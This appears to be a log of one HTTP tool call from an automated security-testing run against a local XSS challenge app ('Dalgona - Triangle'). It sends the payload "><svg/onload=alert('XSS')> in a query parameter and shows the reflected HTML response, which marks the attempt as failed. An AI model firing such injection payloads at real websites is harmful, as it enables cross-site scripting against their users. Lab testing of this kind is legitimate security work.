# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: test_svg_onload_bypass
- **Call ID**: 3Io3JC9RsMCAHaKd2rkOLYN1wN0

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: svg
method: GET
query-params: name="><svg/onload=alert('XSS')>
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32823/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32823/page)
[info] request packet (227 bytes):
GET /page?name=%22%3E%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32823
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32823 is open
[info] dns: 424ns, connect: 191.533µs, server: 195.865274ms, total: 197.721709ms
[info] response: HTTP/1.0 200 OK (body size: 922)
[info] response packet [size:1077] saved to /home/djx/yakit-projects/temp/http-response-2325091211.txt
[info] response packet (1077 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 06:30:19 GMT
Content-Length: 922


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><svg/onload=alert()>">
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: svg
[info] keyword match:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value=""><svg/onload=alert()>">
                                                                                                  ^~~~                
  24 |                 </form>
  25 |             </div>
  26 |         </div>

``````````

## STDERR

(empty)
